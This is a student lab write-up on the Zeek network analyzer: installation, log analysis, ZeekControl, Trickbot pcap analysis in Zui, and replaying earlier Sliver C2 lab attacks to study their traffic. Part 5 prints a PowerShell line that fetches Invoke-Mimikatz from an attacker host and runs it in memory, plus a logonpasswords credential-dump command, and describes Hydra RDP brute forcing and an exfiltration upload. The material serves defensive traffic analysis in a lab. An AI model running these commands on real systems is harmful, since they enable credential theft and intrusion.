In this lab, I will be exploring **Zeek,** a free and open source network analysis utility.

For this lab, we will use the VMs:

* kali01 (Kali Linux)
* xubuntu-lan (Xubuntu Linux)

# Part #1 - Installing Zeek

Start by SSH'ing from kali01 to xubuntu-lan with ```ssh username@Linux-ip-address```

![image](https://github.com/user-attachments/assets/50377e7f-3259-4ffd-852a-d0a4b60517bc)

From here, add the source for Zeek to your repositories with ```echo 'deb http://download.opensuse.org/repositories/security:/zeek/xUbuntu_22.04/ /' | sudo tee /etc/apt/sources.list.d/security:zeek.list```

![image](https://github.com/user-attachments/assets/49580f94-525b-4605-9f17-5ee748c56ce9)

Then download Zeek with ```curl -fsSL https://download.opensuse.org/repositories/security:zeek/xUbuntu_22.04/Release.key | gpg --dearmor | sudo tee /etc/apt/trusted.gpg.d/security_zeek.gpg > /dev/null```

![image](https://github.com/user-attachments/assets/6e11fa1f-8804-4fee-a23d-98f4b060e74b)

update with ```sudo apt update``` and install with ```sudo apt install zeek-6.0```

![image](https://github.com/user-attachments/assets/3d63dfd5-525c-44d6-96b5-432db0dedae8)

![image](https://github.com/user-attachments/assets/e1c31496-ff14-4849-99e9-c67ea0ad7935)

We need to create a new directory ```/traffic``` with ```mkdir ~/traffic```

![image](https://github.com/user-attachments/assets/2a6b5025-bb5c-4c7d-8f18-37fdfdfee916)

Now we need to edit the .bashrc config file with ```nano ~/.bashrc```

Then add these lines to the bottom of the file:

```
PATH=$PATH:/opt/zeek/bin
export PATH
```

![image](https://github.com/user-attachments/assets/d3517cd8-5cd3-4fe3-9229-6e575437f122)

Then save and exit

Then reload .bashrc with ```source ~/.bashrc```

Then, check the installed version of zeek with ```zeek --version

## Deliverable #1.1 – Show the version number of Zeek after installing it on your Linux system

![image](https://github.com/user-attachments/assets/ac2ff350-7afb-4684-b2e9-028a83029631)

Zeek 6.0.8 is installed

# Part #2 – Capturing and Analyzing Network Traffic

Start by navigating to the ~/traffic directory with ```cd traffic```

Let's start a capture with ```sudo /opt/zeek/bin/zeek -i <interface> –C -w traffic.pcap```

![image](https://github.com/user-attachments/assets/759f85df-5969-456d-a0db-29753560b4f1)

HINT: if you don't know what your interface is called, you can find it with ```ifconfig```

While the capture is running, open another SSH session in another terminal and ```ping google.com``` (cancel it after a few hits)

![image](https://github.com/user-attachments/assets/31ff8e24-4247-49c2-bc2f-4b36a8c0bbd4)

Then end the capture on the first terminal with ```ctrl+c```

![image](https://github.com/user-attachments/assets/cec02511-8265-430f-bad5-bbfbf1f566b9)

Now run ```file traffic.pcap```

## Deliverable #2.1 – Run the Linux ‘file’ command against the traffic.pcap file and provide a screenshot of the result.

![image](https://github.com/user-attachments/assets/123a5030-fcfe-4442-a787-2cfbd6cee691)

Now we will analyze the capture file, use this command: ```sudo /opt/zeek/bin/zeek –Cr traffic.pcap```

![image](https://github.com/user-attachments/assets/4d43f0fc-033b-437e-abf1-0c1e7586b435)

See the new files created with ``ls```

## Deliverable #2.2 – How many files were created, and what do they represent?

![image](https://github.com/user-attachments/assets/3c566da2-5149-4a0b-b1a8-f0b2f146f97d)

4 new files were created:

* conn.log - connection summaries

* dns.log - DNS requests and responses

* packet_filter.log - packet filter configuration and behavior

* reporter.log - errors and warnings

Do ```cat conn.log | column -t | less -S``` to view the whole table in a readable way

## Deliverable #2.3 – Check the contents of the “conn.log” file. What does the headers in the file mean, and what do values such as (ts, uid, id.orig_h, id.orig_p, etc) represent?

![image](https://github.com/user-attachments/assets/5db3f832-4f6c-40f5-8b86-69794d4178fa)

For some reason, the column labels were offset each one to the right, so to read it, we need to look at the columns one to the left of the label.

**Headers:**

* #separator - The character used to separate fields in the log.

* #set_separator - character used to separate multiple values within a single field

* #empty_field - character used to designate empty or void field

* #unset_field - character used to specify when a field is not applicable

* #path - specifies what type of log file is is (conn in this place)

* #open - timestamp of when the recording started

* #fields - the types of data contained within the log

* #types - the form the data takes (count, string, etc)

* #close - timestamp of when the recording ended

**Value Fields:**

* ts - timestamp of connection

* uid - unique string of characters assigned for connection to identify it

* id.orig_h - IP address of the machine that initiated the connection

* id.orig_p - port number on the originating machine

* id.resp_h - responding IP address

* id.resp_p - port number of the responding host

* proto - protocol #

* service - function associated with the connection if possible (ex DNS)

* duration - duration of connection in seconds

* orig_bytes - Number of bytes sent by originating host

* resp_bytes - Number of bytes sent by responding host

* conn_state - state of the connection 

* local_orig - Whether the originating host is on the same network as the monitored network

* local_resp - Whether the responding host is on the same network as the monitored network

* missed_bytes - Number of bytes lost

* history - String representing events/states connection went through

* orig_pkts - Number of packets sent by originating host

* orig_ip_bytes - Number of bytes sent by originating host

* resp_pkts - Number of packets sent by responding host

* resp_ip_bytes - Number of bytes sent by responding host

* tunnel_parents - Connection from which current connection originates (used with encapsulation and tunneling)

This is a LOT of info! let's cut it down to a smaller amount of information with **zeek-cut** 

do: ```cat conn.log | zeek-cut id.orig_h id.orig_p id.resp_h id.resp_p proto```

## Deliverable #2.4 – What are the results displayed, and how could we add to those results the duration and a unique identifier for each entry?

![image](https://github.com/user-attachments/assets/c8b39edf-d974-4e5b-801f-655137b0746e)

What we get is the originating IP, originating port, responding IP, responding port, and protocol for each connection, in that order.

If we wanted to add duration, we simply need to add ```uid``` and ```duration``` to the command string.

The command that lists all seven of these fields would look something like this:

```cat conn.log | zeek-cut uid id.orig_h id.orig_p id.resp_h id.resp_p proto duration```

![image](https://github.com/user-attachments/assets/7d7e6b33-9f3f-47a7-8441-ca1bc53d9081)

Now we will create a new capture, this time instead of just pinging google.com, we will also:

* ping champlain.edu

* curl ashemery.com (```curl https://ashemery.com/index.html```)

* Download the SysInternal suite (use ```wget https://download.sysinternals.com/files/SysinternalsSuite.zip```)

![image](https://github.com/user-attachments/assets/def91648-b889-455b-8998-75cf69754908)

![image](https://github.com/user-attachments/assets/2ae76ce4-fe36-472d-8137-7d441cf2399d)

![image](https://github.com/user-attachments/assets/3374bb10-14e6-4383-95a5-5e36247ee5df)

## Deliverable #2.5 – Where did you find the details for the domains you accessed in your testing? Provide answers for each of the three tests you made at the beginning of this part of the lab.

The key to finding domain details lies in one of the other zeek files, ```dns.log```

![image](https://github.com/user-attachments/assets/74f18b08-ec3d-427d-a41a-f3fe7c51d602)

We can use ```zeek-cut``` against this file as well. Say we only want to look at timestamp, uid, protocol, domain name, query type number, query type name, and result of query (in that order)

We will use ```cat dns.log | zeek-cut ts uid proto query qtype qtype_name rcode_name | column -t -s $'\t'``` (the bit on the end is to fix the formatting)

![image](https://github.com/user-attachments/assets/6b100f69-ec26-4964-b8e5-514a58985dd5)

Here, we can see a bit of domain data about the four domains we interacted with during the test session: google.com, champlain.edu, ashemery.com, and download.sysinternals.com

# Part #3 – Configuring Zeek using ZeekControl

We can control Zeek by invoking it directly from the Linux Terminal like this, but we can also control it using the **ZeekControl shell** which is more convenient and offers a more advanced feature set.

To start the ZeekControl shell, do ```sudo /opt/zeek/bin/zeekctl``` (the sudo is necessary)

![image](https://github.com/user-attachments/assets/57415152-bc12-4a92-b686-650d9e86bc1c)

## Deliverable #3.1 – What are the results for the following:

### 1. Status of Zeek

run ```status```

![image](https://github.com/user-attachments/assets/e3fc5a4f-d911-45e7-948c-a229729ae788)

The status is **stopped**

### 2. Type of deployment

run ```nodes```

![image](https://github.com/user-attachments/assets/a465a2ba-ae7c-4bf0-b372-e40bc4cc5c63)

The deployment type is **standalone**

### 3. Where is it running

We enter ```config```

![image](https://github.com/user-attachments/assets/dac56b7b-7cf7-4ec1-b23e-176faf9d0222)

![image](https://github.com/user-attachments/assets/d8586957-4a28-4783-9d0a-77603120f129)

Zeek runs from ```/opt/zeek/bin/zeek```

### 4. When did it start

If we **deploy** zeek from the ZeekControl command prompt with ```deploy```, then run ```status``` again, it will tell us when the capture started

![image](https://github.com/user-attachments/assets/9ae9a951-8fd3-42dc-a5ec-4916cbd77cc2)

NOTE: to make this work I needed to modify ```/opt/zeek/etc/node.cfg``` and change the ```interface``` to ```ens160```

![image](https://github.com/user-attachments/assets/c6b08916-a8c8-4ff5-b555-294fb3a50f87)

## Deliverable #3.2 – Answer based on that the following:

You can also use the ```help``` command to learn more about other commands

![image](https://github.com/user-attachments/assets/0558abbf-732e-4a74-b2d9-c783618d5eee)


### 1. Print the disk usage stats

Use ```df```

![image](https://github.com/user-attachments/assets/806857ad-a61b-48ed-b40a-6962a11017b1)

### 2. What scripts are currently loaded

Use ```scripts```

![image](https://github.com/user-attachments/assets/e72cb509-4cfd-487c-ab01-d97065a10fe6)

plus many more

### 3. What does the deploy command do

ZeekControl deploy will do the following things:
* If deploying for the first time: Performs initial setup, starts Zeek
* Restarts Zeek Service
* Updates configuration (applying any changes made to config and script files)

![image](https://github.com/user-attachments/assets/a32ef692-1925-447e-936c-a7b73bd1b5b5)

### 4. Where is the zeekbase and zeekscriptdir for Zeek

We find this with ```config```

![image](https://github.com/user-attachments/assets/34dbf8a6-5228-4eb0-a2f2-9fd252046cd1)

zeekbase is at /opt/zeek

zeekscriptdir is at /opt/zeek/share/zeek

### 5. What is the running version of Zeek

This is also found with ```config```

![image](https://github.com/user-attachments/assets/20f4f25a-86d8-4995-b60e-3e3bc23efbf9)

Version is 2.5.0-24

### 6. Where are the logs of Zeek stored

Also found with ```config```

![image](https://github.com/user-attachments/assets/eb6420bb-20d1-433e-9fe5-489a5bc367ab)

The location is /opt/zeek/logs

Now, we exit the ZeekControl shell with ```exit```

![image](https://github.com/user-attachments/assets/108af2f2-6fa2-4414-8f9a-82602c116d76)

# Part #4 - Using Zeek Scripts

Zeek can run custom-made scripts for more advanced features. In this section, we will run a script to extract all the files that were seen within the Pcap. Old zeek secripts use the ```.bro``` extensions and new ones use ```.zeek```

On xubuntu-lan, use Firefox to download the four zip files from here: https://drive.google.com/drive/u/1/folders/1aiiRUa1Iy6SejtSYYiaR4wPn8wwwlvO9

![image](https://github.com/user-attachments/assets/1a28cd0e-433d-4d20-8b69-9a5494f20bbd)

Then move each to a separate directory and unzip

![image](https://github.com/user-attachments/assets/b71449ad-4dc7-4cf5-a28a-50331203da3d)

You may need to install unzip with ```sudo apt install unzip```

Now, back on the ssh session from kali, navigate to ```/home/champuser/environment``` (or wherever you put the infection-in-AD-environment file)

![image](https://github.com/user-attachments/assets/f0cdc94a-b672-425b-af01-4c5d5bb61120)

and run ```sudo /opt/zeek/bin/zeek –Cr 2018-05-24-Trickbot-infection-in-AD-environment.pcap extract-all-files.zeek```

![image](https://github.com/user-attachments/assets/20e047a9-dd47-4ef9-b1f6-d217cc7e809f)

Then change to the directory with Trickbot-infection-on-single-host

![image](https://github.com/user-attachments/assets/83b5c6aa-6907-49c3-91ec-8df1582de9a0)

And run ```sudo /opt/zeek/bin/zeek –Cr 2018-05-24-Trickbot-infection-on-single-host.pcap```

## Deliverable #4.1 – After running the previous command, what changed in the directory where the results are stored?

![image](https://github.com/user-attachments/assets/fb8fdc56-5dd1-4ea1-ae5d-d3e726a1f14e)

Running zeek created new files in both directories.

For Trickbot-infection-on-single-host.pcap...
* conn.log
* dns.log
* files.log
* http.log
* packet_filter.ing.log
* pe.log
* ssl.log
* x509.log

For Trickbot-infection-in-AD-environment.pcap...
* analyzer.log
* dce_rpc.log
* files.log
* kerberos.log
* packet_filtering.log
* smb_files.log
* ssl.log
* x509.log
* conn.log
* dns.log
* http.log
* ntlm.log
* pe.log
* smb_mapping.log
* weird.log
* plus a new folder of extracted files

![image](https://github.com/user-attachments/assets/ce04f4b2-5a54-4fa2-a56c-0df576e451fc)

## Deliverable #4.2 – How can we check what file types are extracted?

For the log files, we can tell that they are log files by the ```.log``` file extension.

For the extracted files in ~/environment/extract_files, they have no file extensions. But if we poke around in a few, we can see that they are raw network captures of the listed protocols (HTTP, SSL, SMB)

Naturally, the SSL and SMB ones are pretty unreadable due to encryption

![image](https://github.com/user-attachments/assets/0d9c186a-390b-42db-b6bd-b46e99121ae2)

![image](https://github.com/user-attachments/assets/563b8fff-9a17-4b18-8959-4ec33797afc4)

However, the HTTP ones have readable data about system configurations and network connections that we can analyze

![image](https://github.com/user-attachments/assets/3a761c16-6acc-4f90-8c3c-0955afefb235)

## Deliverable #4.3 How can we identify each file and from where it was downloaded?

We can identify the files by looking in their names for protocol and (in the case of HTTP) reading the contents manually.

We can identify each file by the string of characters at the end of its name, this is its **uid**. This is also the key to figuring out where it was downloaded from.

If we look in another of the log files, ```files.log``` we can get more detailed information about the files. To put it in a readable format, do ```column -t files.log | less -S```

Be wary that all the columns will be offset one to the left like earlier.

If we look under the ```id.orig_h``` field, we can see the packet's originating IP address (where it was downloaded from).

We can match the entries in ```files.log``` to the files themselves in ```/extract_files/```

![image](https://github.com/user-attachments/assets/1528834a-5178-4457-b475-6b505e1ac454)

# Part #5 - Sliver C2 Traffic Analysis

In this section, we will redo some of the attacks from the [Sliver C2 - Part 2 Lab](https://github.com/jacobwilliams100/sec-440/wiki/Sliver-C2-%E2%80%90-Lab-2) to generate some traffic for us to analyze using Zeek.

## Task #1 - You are required to redo the RDP Brute Force Attack

We will do this with **Hydra**

Install Hydra with ```sudo apt install hydra```

![image](https://github.com/user-attachments/assets/438b6da4-bed9-403f-8985-b8a6c49d7f4b)

Create users.txt and passwords.txt (make sure you have at least one legitimate combination)

![image](https://github.com/user-attachments/assets/ea50faae-5ae4-44b9-b44b-8d749e44d270)

Start a new capture

![{10BBCE19-A3BA-4D0C-A10E-11CA4DB3635B}](https://github.com/user-attachments/assets/093a18a0-f636-4417-8861-8eb5fd505a2c)

Now in another window, run hydra against **wks1** using **users.txt** and **passwords.txt**

![image](https://github.com/user-attachments/assets/ee11e0e0-7640-4b11-b8c8-b4c74a0fa88c)

Then stop the capture

![{1C600B2A-6681-4DE6-9F63-686122FB041A}](https://github.com/user-attachments/assets/4f7c2292-070b-4976-9166-27a63062b366)

New files will be created without manually extracting the capture because Zeek was deployed earlier

![image](https://github.com/user-attachments/assets/de9b58fd-af1f-4789-8dde-aeac3c9c365e)

One of these id ```rdp.log``` which contains details about **Remote Desktop Protocol**, the thing Hydra uses

If we view the contents of rdp.log with ```cat rdp.log | column -t | less -S``` we can see this information in an organized way

### Deliverable #5.1 – Explain with screenshots as proof which files will you use to analyze the traffic generated by Task #1. How will you do that?

![{29AC6B01-5F01-4584-A210-5EFE1A030826}](https://github.com/user-attachments/assets/79c0df2b-61a3-4fb5-b386-837aa9a3bf89)

(the column offset issue sadly persists)

We can see the IP (10.0.5.8 for all, as expected), port (3389 for RDP) and, most importantly, the user of the attempted login with the ```cookie string``` header

We can also find information about RDP encryption in ```ssl.log```

![{2475C3D4-347A-4F60-9FC1-0F091C8B4960}](https://github.com/user-attachments/assets/f359331f-4370-4e70-8205-f59fd83e7815)

**NOTE:**

At this point, I realized that **promiscuous mode** would allow **ubuntu-lan** to see traffic between other hosts on the same network, such as **kali01** and **wks1**. I could have simply repeated the last step (Hydra) from the Sliver C2 part 2 lab on **kali01**. There was no need to redo the Hydra installation on **ubuntu-lan** but it is done anyway so I will simply proceed. But I will complete the next tasks using **kali01** and **wks01**.

## Task #2 - You are required to redo the PsExec task

Starting a capture (in a new folder, preferably)

![image](https://github.com/user-attachments/assets/effd0f6a-7585-44eb-b6dc-c6d3236ad79b)

Use the active session to **wks01** to upload **PsExec64.exe** as **ps.exe**

![image](https://github.com/user-attachments/assets/36936424-3984-4cc6-85d0-cde3088b6af6)

Running **ps.exe** on **wks01** to get domain login

![image](https://github.com/user-attachments/assets/f60b73ff-b810-4d1a-8b59-a8ad6d49268d)

Stopping capture

![image](https://github.com/user-attachments/assets/ae7efcac-1350-4fea-b40e-92c78bcc1b25)

Notice we have new files now

![image](https://github.com/user-attachments/assets/cc70055c-920b-48c4-a21b-d5e59b1c07fa)

## Deliverable #5.2 – Explain with screenshots as proof which files will you use to analyze the traffic generated by Task #2. How will you do that?

This task required two major actions, uploading **PSExec64.exe** to **wks01** (which uses GoLang's OS package command handler to create a file and write to it over **SSH** ) and **wks01** logging into **ad01** (which uses **Kerberos**)

To analyze the uploading of **PSExec64.exe** we will look in **conn.log** with ```cat conn.log | column -t | less -S```

![image](https://github.com/user-attachments/assets/ffbd0fb4-e8cb-43e5-9268-a16be091c9e8)

We can see that this traffic represents the transmission of **PSExec64.exe** because the IP addresses match (10.0.5.110 (kali) to 10.0.5.8 (wks01)) and it contains the largest number of bytes (which represents a file being transferred over)

To analyze **wks01** logging into **ad01** we will look in ```kerberos.log``` with ```cat kerberos.log | column -t | less -S```

![image](https://github.com/user-attachments/assets/8c1a3043-929d-48af-8526-60ccbe1ff33a)

Notice, this shows connections from **wks01** (10.0.5.8) to **ad01** (10.0.5.5) and shows information about the username and domain being requested on Kerberos.

## Task #3 - You are required to redo the Running Mimikatz Directly from Memory

Things are mostly still set up from the Sliver C2 Part 2 lab, so we will go ahead and start the process

Once again, we start a new capture (in a new folder)

![image](https://github.com/user-attachments/assets/b095b4d1-0197-49ac-b83f-d67b10aceac6)

use the active session, start a **shell** and download **Mimikatz** from the **kali web server** to **memory** with:

```(New-Object System.Net.WebClient).DownloadString('http://10.0.5.110/files/Invoke-Mimikatz.ps1') | IEX```

and run Mimikatz with ```Invoke-Mimikatz -Command "sekurlsa::logonpasswords```

![image](https://github.com/user-attachments/assets/3ff6a8be-b6cc-46fa-bdcb-5403eb747aec)

We should get similar output from last lab. Once you get the output, close the session

![image](https://github.com/user-attachments/assets/112cca37-df86-4107-9dca-23cf7a88d212)

And end the capture

![image](https://github.com/user-attachments/assets/d69abe0f-9437-4d8b-a899-d6d3b64db430)

There will now be new log files to look through!

![image](https://github.com/user-attachments/assets/1f93e30b-afa9-49e8-b568-6504f10ba80a)

## Deliverable #5.3 – Explain with screenshots as proof which files will you use to analyze the traffic generated by Task #3. How will you do that?

This operation consisted of two seperate actions, the process of downloading **Mimikatz** to memory from the kali web server (10.0.5.110) using HTTP, and actually running **Mimikatz** to **dump logged-in credentials from memory**. Only the former action creates network traffic.

For the download operation, we can find the details in **http.log**

We can view the details with ```cat http.log | column -t | less -S```

In this file, we can see where **wks-01**(10.0.5.8) downloaded the file **/files/Invoke-Mimikatz.ps1** from **kali01** (10.0.5.110) on **port 80** (HTTP non-secure) using the **GET** method

![image](https://github.com/user-attachments/assets/6f41f580-dfe0-4a97-b052-734fed900b6a)

## Task #4 - You are required to redo the Exfiltration using hte up.ps1 PowerShell script.

Like the last step, stuff is mostly already set up to do this again (PHP, web server, upload script)

We start a capture (once again, in a new folder)

![image](https://github.com/user-attachments/assets/241ddc40-fd4e-4b46-987a-3e680f408f6d)

We enter the session to **wks1**, start a **shell*, and put the output of a few system information commands into ```C:\Users\Public\Documents\info.txt```

Then switch directories to ```C:\Users\Public\Documents``` and run the ```up.ps1``` script

![image](https://github.com/user-attachments/assets/aefb6de9-e303-48c3-82a5-8fa5aa8367ed)

Check to see if **info.txt** is in ```/var/www/html/uploads```

![image](https://github.com/user-attachments/assets/ac3b1de3-18cf-45c4-abe5-714f639d60cb)

Then end the capture

![image](https://github.com/user-attachments/assets/1594fd69-541c-4d1f-8b0b-f82606b0f778)

## Deliverable #5.4 – Explain with screenshots as proof which files will you use to analyze the traffic generated by Task #4. How will you do that?

There will now be new log files created by Zeek.

The part of this task that produces traffic is running the ```up.ps1``` script to upload info.txt to ```/var/www/html/uploads``` on **kali01** (10.0.5.110). This uses HTTP (non-secure) which is **port 80** and will use the **POST** method.

Because of this, we will find it in the ```http.log``` file. Do this with ```cat http.log | column -t | less -S```

![image](https://github.com/user-attachments/assets/cedc3c57-41b0-4625-b71d-3ff1df90d548)

Here, we can see many of the details about the upload, including the IPs (10.0.5.8 to 10.0.5.110) the port (80) the HTTP method (POST) and the PHP page used (upload.php)

We can even see the reponse code (200 OK)

![image](https://github.com/user-attachments/assets/c4d3c2cd-d8d2-49f7-a6ad-2f9b59a396c8)

# Part 6 - Traffic Analysis using Zui

In this part, we will be using **Zui** a GUI-based tool for Zeek to analyze some pcap files to search for malicious traffic.

I was having some issues with slow connectivity to vcenter from my host PC, so I decided to complete this section on my host PC.

Start by downloading Zui from https://www.brimdata.io/download/ and installing

![image](https://github.com/user-attachments/assets/4514452b-3cbf-4c79-b7aa-b889c7a5b789)

![image](https://github.com/user-attachments/assets/07aa84b4-d62a-44d9-aa19-44cdbd3c064c)

![image](https://github.com/user-attachments/assets/26a91369-c3d9-414e-9d1d-7ac1fc2a3882)

Then download the infected capture files from https://malware-traffic-analysis.net/2018/05/24/index2.html and put them in a separate folder

![image](https://github.com/user-attachments/assets/cc746f43-f112-4b21-9c36-0264a46a8e08)

![image](https://github.com/user-attachments/assets/c5789b63-2779-47b3-8421-32b4b95108e0)

Load the captures into ZUI

## Deliverable #6.1 – Show all of the executables that were downloaded and are seen within the “2018-05-24-Trickbot-infection-in-AD-environment.pcap” file.

I identified two .exe files downloaded (using SMB):
* \WINDOWS\lgwgf4lrucfcaa_vo6bqb08eo1nja1f4d_h2dnradrkw11hvguuphvk__7sg7rwb.exe
* \WINDOWS\44783m8uh77g8l8_nkubyhu5vfxxbh878xo6hlttkppzf28tsdu5kwppk_11c1jl.exe

![image](https://github.com/user-attachments/assets/7ebb22d1-32be-44e7-96c3-f1d922f02583)

![image](https://github.com/user-attachments/assets/2e3856c4-4d6d-43ba-9d74-1279134ee862)

![image](https://github.com/user-attachments/assets/5edf3fdd-a142-432f-9824-e859ee8c6e44)

## Deliverable #6.2 – Find a way to apply filters based on smb and find which null session connection was attempted to a domain not an IP address.

After doing some reasearch, I found that ```smb_mapping.log```contains mappings between SMB shares and associated domain names, so this is what I need to be querying.

These two connections seem to indicate that they are SMB "null session" because of the "null" service field, being port 445 (SMB) and including a domain path (dynatuning.com)

![image](https://github.com/user-attachments/assets/08f91695-f2f9-4e40-bdb9-c1746cdb4c84)

If we search the other logs for connections matching these uids, we can extract more details

![image](https://github.com/user-attachments/assets/690d51ad-0c9c-4c7c-833e-da134d7ccc0f)

![image](https://github.com/user-attachments/assets/529b33b9-1115-44ba-ad8f-980c95ca5942)

## Deliverable #6.3 – Find a way to apply filters based on http and find all the files that were downloaded and had the user-agent “WinHTTP loader/1.0”.

This was easier. I just needed to set the _path to "http" and search for entries where the user agent was equal to "WinHTTP loader/1.0"

![image](https://github.com/user-attachments/assets/db297b2b-c1cd-45aa-8130-b424af0ca7e1)

This query shows the download of two files from the IP 92.53.67.105

* toler.png
* table.png

![image](https://github.com/user-attachments/assets/03d4dd89-08b7-427a-a9d2-e598026095f8)

# Part #7 - Reflection

This was the second most challenging lab yet. Zeek is certainly a very powerful tool, but has a steep learning curve. I did research online to learn about the different types of Zeek ```.log```s In the process of trying to read the log files, I learned about some different ways of displaying dense text in the Linux CLI, especially the ```column``` utility, which helped me better format the raw data for easier analysis. I also came across various commands and options for filtering and parsing logs efficiently, such as using grep, awk, and cut to extract relevant data from the logs. Zui was challenging at first because I did not know how to write queries for it, but after reading some online guides, I figured out how to write rudimentary queries to find specific packets I was looking for. I definitely see why it is more useful than reading through the ```.log``` files manually.
